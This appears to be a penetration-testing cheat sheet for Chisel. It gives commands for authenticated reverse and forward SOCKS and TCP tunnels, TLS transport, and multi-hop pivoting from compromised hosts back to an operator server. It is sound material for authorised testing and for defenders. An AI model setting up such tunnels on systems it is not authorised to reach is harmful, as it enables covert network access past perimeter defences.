---
title: "Chisel Cheat Sheet: Reverse Tunnels, SOCKS and TCP Forwarding"
description: >-
  Chisel commands for authenticated TCP and SOCKS tunnels, forward and reverse listeners, TLS, server fingerprints and multi-hop connections.
icon: wave-square
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Chisel

## Chisel — Cheat Sheet

{% hint style="info" %}
**What is Chisel?**

Chisel carries TCP or UDP streams inside an HTTP transport secured with SSH. A normal remote listens on the client side; an R: remote listens on the server side when reverse forwarding is enabled.
{% endhint %}

<details open>

<summary>Server Setup</summary>

Run the server where reverse listeners should appear. Replace SERVER, USER:PASS and the printed FINGERPRINT. The saved SSH key keeps its fingerprint stable.

{% code title="Generate a stable server SSH key" overflow="wrap" %}
```bash
chisel server --keygen chisel-server.pem
```
{% endcode %}

{% code title="Enable authenticated TCP, reverse and forward SOCKS tunnels" overflow="wrap" %}
```bash
chisel server --keyfile chisel-server.pem -p 8080 --reverse --socks5 --auth USER:PASS
```
{% endcode %}

</details>

<details open>

<summary>Client Tunnels</summary>

Reverse destinations are reached by the client; normal forward destinations by the server. For reverse TCP, DESTINATION=127.0.0.1 means the client host itself. Use its port 5985 for WinRM, then connect to the operator loopback and chosen LOCAL_PORT. On Windows use the matching executable.

{% code title="Reverse SOCKS: server loopback listener, client-side destinations" overflow="wrap" %}
```bash
chisel client --auth USER:PASS --fingerprint FINGERPRINT http://SERVER:8080 R:127.0.0.1:1080:socks
```
{% endcode %}

{% code title="Reverse TCP: expose a service reached from the client" overflow="wrap" %}
```bash
chisel client --auth USER:PASS --fingerprint FINGERPRINT http://SERVER:8080 R:127.0.0.1:LOCAL_PORT:DESTINATION:DESTINATION_PORT
```
{% endcode %}

{% code title="Forward TCP: client listener, server-side destination" overflow="wrap" %}
```bash
chisel client --auth USER:PASS --fingerprint FINGERPRINT http://SERVER:8080 127.0.0.1:LOCAL_PORT:DESTINATION:DESTINATION_PORT
```
{% endcode %}

{% code title="Forward SOCKS: proxy destinations are reached by the server" overflow="wrap" %}
```bash
chisel client --auth USER:PASS --fingerprint FINGERPRINT http://SERVER:8080 127.0.0.1:1080:socks
```
{% endcode %}

</details>

<details open>

<summary>TLS &amp; Transport Options</summary>

The TLS certificate must match SERVER. For automatic certificates use server --tls-domain DOMAIN on port 443 with DNS/ACME reachability. --tls-skip-verify belongs to the client and is only a lab-certificate fallback. Optional client flags: --keepalive 25s, --header "User-Agent: Mozilla/5.0" and --proxy http://PROXY:PORT. Choosing port 80/443 alone does not enable TLS or guarantee firewall access.

{% code title="Server HTTPS with an existing certificate and key" overflow="wrap" %}
```bash
chisel server --keyfile chisel-server.pem -p 443 --reverse --auth USER:PASS --tls-cert server.crt --tls-key server.key
```
{% endcode %}

{% code title="Client HTTPS using a private certificate authority" overflow="wrap" %}
```bash
chisel client --auth USER:PASS --fingerprint FINGERPRINT --tls-ca ca.pem https://SERVER:443 R:127.0.0.1:1080:socks
```
{% endcode %}

</details>

<details open>

<summary>Multi-Hop Pivoting</summary>

Reuse the operator server from Server Setup. Run the first command on PIVOT1 and the second on PIVOT2. PIVOT2 must reach PIVOT1:8081; this relays its transport to the operator server. The operator receives separate SOCKS listeners on 1080 and 1081. Select each using a dedicated proxy configuration.

{% code title="First pivot: SOCKS plus a transport relay for the next pivot" overflow="wrap" %}
```bash
chisel client --auth USER:PASS --fingerprint FINGERPRINT http://OPERATOR:8080 R:127.0.0.1:1080:socks 0.0.0.0:8081:127.0.0.1:8080
```
{% endcode %}

{% code title="Second pivot: connect through the first pivot" overflow="wrap" %}
```bash
chisel client --auth USER:PASS --fingerprint FINGERPRINT http://PIVOT1:8081 R:127.0.0.1:1081:socks
```
{% endcode %}

</details>

SOCKS client configuration and Ligolo-ng: [Pivoting & Port Forwarding](pivoting-port-forwarding.md). [Chisel documentation](https://github.com/jpillora/chisel).
